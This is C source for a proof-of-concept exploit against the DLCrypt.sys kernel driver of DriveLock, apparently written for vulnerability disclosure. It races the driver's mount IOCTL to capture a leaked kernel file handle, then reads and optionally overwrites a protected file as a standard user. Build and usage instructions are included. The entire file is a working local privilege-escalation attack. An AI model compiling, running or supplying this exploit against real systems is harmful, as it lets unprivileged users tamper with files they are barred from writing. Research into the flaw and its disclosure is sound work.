/*
 * DLCrypt.sys (DriveLock 26.2.2.19868, sha256 3828cf5e...49b3e1)
 * PoC: IOCTL 0x72000 kernel-mode ZwCreateFile without OBJ_FORCE_ACCESS_CHECK /
 *      OBJ_KERNEL_HANDLE, worker thread placed in caller process -> read/write
 *      handle to any file leaks into the caller's handle table.
 *
 * Build (Linux host, MinGW-w64):
 *   x86_64-w64-mingw32-gcc -O2 -municode -o dlcrypt_handle_race.exe dlcrypt_handle_race.c
 *
 * Usage (standard user, test VM only):
 *   dlcrypt_handle_race.exe <target file> [payload file]
 *     target:  e.g. C:\ProtectedTest\admin_only.txt (a file the user cannot write)
 *     payload: optional; if given, target is overwritten with its content.
 *              Without it, the PoC only reports the granted access and reads 16 bytes.
 *
 * WARNING: every mount attempt on a file >= 0x800 bytes makes the driver rewrite
 * bytes 0x209..0x216 of the target. Use a disposable target file.
 */
#include <windows.h>
#include <stdio.h>
#include <string.h>

#define IOCTL_DLCRYPT_MOUNT 0x00072000
#define MOUNT_BUF_SIZE      0x2dc
#define MAX_HANDLE_SCAN     0x10000

static WCHAR g_target_nt[MAX_PATH * 2];  /* target as returned by GetFinalPathNameByHandle (VOLUME_NAME_NT) */
static volatile LONG g_stop;
static volatile HANDLE g_captured;
static BYTE g_preexisting[MAX_HANDLE_SCAN / 4];

static void snapshot_handles(void)
{
    DWORD fl;
    for (ULONG_PTR v = 4; v < MAX_HANDLE_SCAN; v += 4)
        g_preexisting[v / 4] = GetHandleInformation((HANDLE)v, &fl) ? 1 : 0;
}

static DWORD WINAPI scanner(LPVOID unused)
{
    WCHAR p[MAX_PATH * 2];
    (void)unused;
    while (!g_stop) {
        for (ULONG_PTR v = 4; v < MAX_HANDLE_SCAN && !g_stop; v += 4) {
            if (g_preexisting[v / 4] || GetFileType((HANDLE)v) != FILE_TYPE_DISK)
                continue;
            DWORD n = GetFinalPathNameByHandleW((HANDLE)v, p, MAX_PATH * 2, VOLUME_NAME_NT);
            if (n == 0 || n >= MAX_PATH * 2 || _wcsicmp(p, g_target_nt) != 0)
                continue;
            HANDLE dup = NULL;
            if (DuplicateHandle(GetCurrentProcess(), (HANDLE)v, GetCurrentProcess(), &dup,
                                0, FALSE, DUPLICATE_SAME_ACCESS)) {
                g_captured = dup;
                g_stop = 1;
            }
        }
    }
    return 0;
}

/* Resolve the NT path of the target through a handle opened with no data access
 * (FILE_READ_ATTRIBUTES is normally granted via the parent's FILE_LIST_DIRECTORY). */
static BOOL resolve_nt_path(const WCHAR *dos)
{
    HANDLE h = CreateFileW(dos, FILE_READ_ATTRIBUTES, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
    if (h == INVALID_HANDLE_VALUE)
        return FALSE;
    DWORD n = GetFinalPathNameByHandleW(h, g_target_nt, MAX_PATH * 2, VOLUME_NAME_NT);
    CloseHandle(h);
    return n != 0 && n < MAX_PATH * 2;
}

static HANDLE open_device(void)
{
    const DWORD acc[] = { GENERIC_READ | GENERIC_WRITE, GENERIC_READ, 0 };
    for (int i = 0; i < 3; i++) {
        HANDLE h = CreateFileW(L"\\\\.\\DLCrypt", acc[i], FILE_SHARE_READ | FILE_SHARE_WRITE,
                               NULL, OPEN_EXISTING, 0, NULL);
        if (h != INVALID_HANDLE_VALUE)
            return h;
    }
    return INVALID_HANDLE_VALUE;
}

int wmain(int argc, WCHAR **argv)
{
    if (argc < 2) {
        fwprintf(stderr, L"usage: %ls <target file> [payload file]\n", argv[0]);
        return 1;
    }
    const WCHAR *target = argv[1];

    /* Show the target is not writable by this user directly. */
    HANDLE direct = CreateFileW(target, GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (direct != INVALID_HANDLE_VALUE) {
        wprintf(L"[!] target is already writable by this user; pick a protected file\n");
        CloseHandle(direct);
        return 1;
    }
    wprintf(L"[*] direct GENERIC_WRITE open failed (error %lu), as expected\n", GetLastError());

    if (!resolve_nt_path(target)) {
        wprintf(L"[-] cannot resolve NT path of target (error %lu)\n", GetLastError());
        return 1;
    }
    wprintf(L"[*] target NT path: %ls\n", g_target_nt);

    HANDLE dev = open_device();
    if (dev == INVALID_HANDLE_VALUE) {
        wprintf(L"[-] cannot open \\\\.\\DLCrypt (error %lu)\n", GetLastError());
        return 1;
    }

    snapshot_handles();
    HANDLE th = CreateThread(NULL, 0, scanner, NULL, 0, NULL);
    if (!th)
        return 1;

    BYTE *buf = (BYTE *)calloc(1, MOUNT_BUF_SIZE);
    if (!buf)
        return 1;

    for (DWORD attempt = 0; attempt < 2000 && !g_stop; attempt++) {
        memset(buf, 0, MOUNT_BUF_SIZE);
        /* +0x004: WCHAR path, driver prepends "\??\" */
        wcsncpy((WCHAR *)(buf + 0x4), target, 0x103);
        /* +0x20c: password (any value; decryption is expected to fail) */
        memcpy(buf + 0x20c, "x\0", 2);
        *(DWORD *)(buf + 0x258) = 25;                          /* drive letter index 'Z' (<= 25) */
        *(DWORD *)(buf + 0x25c) = 0x5000 + attempt;            /* unique \Device\DLCryptVolume_N */
        *(DWORD *)(buf + 0x26c) = 0;                           /* not read-only -> GENERIC_WRITE */
        *(DWORD *)(buf + 0x274) = 0;                           /* share READ|WRITE */
        *(DWORD *)(buf + 0x27c) = 1;                           /* run worker inside a process ...   */
        *(ULONGLONG *)(buf + 0x2d0) = 0;                       /* ... namely the caller (PID 0)     */

        DWORD ret = 0;
        DeviceIoControl(dev, IOCTL_DLCRYPT_MOUNT, buf, MOUNT_BUF_SIZE, buf, MOUNT_BUF_SIZE, &ret, NULL);
        if (attempt % 50 == 0)
            wprintf(L"[*] attempt %lu, driver status %lu\n", attempt, *(DWORD *)buf);
    }
    g_stop = 1;
    WaitForSingleObject(th, INFINITE);
    CloseHandle(th);
    free(buf);
    CloseHandle(dev);

    if (!g_captured) {
        wprintf(L"[-] handle not captured (race lost or device secured)\n");
        return 1;
    }

    wprintf(L"[+] captured leaked handle %p to protected file\n", g_captured);
    BYTE head[16] = {0};
    DWORD rd = 0;
    SetFilePointer(g_captured, 0, NULL, FILE_BEGIN);
    if (ReadFile(g_captured, head, sizeof head, &rd, NULL)) {
        wprintf(L"[+] read %lu bytes:", rd);
        for (DWORD i = 0; i < rd; i++) wprintf(L" %02x", head[i]);
        wprintf(L"\n");
    }

    if (argc >= 3) {
        HANDLE pf = CreateFileW(argv[2], GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
        if (pf == INVALID_HANDLE_VALUE) {
            wprintf(L"[-] cannot open payload\n");
            return 1;
        }
        BYTE chunk[4096];
        DWORD n, wr;
        SetFilePointer(g_captured, 0, NULL, FILE_BEGIN);
        while (ReadFile(pf, chunk, sizeof chunk, &n, NULL) && n)
            if (!WriteFile(g_captured, chunk, n, &wr, NULL)) {
                wprintf(L"[-] write failed (error %lu)\n", GetLastError());
                break;
            }
        SetEndOfFile(g_captured);
        CloseHandle(pf);
        wprintf(L"[+] target overwritten as standard user\n");
    } else {
        wprintf(L"[+] handle grants write access; rerun with a payload file to overwrite\n");
    }
    CloseHandle(g_captured);
    return 0;
}
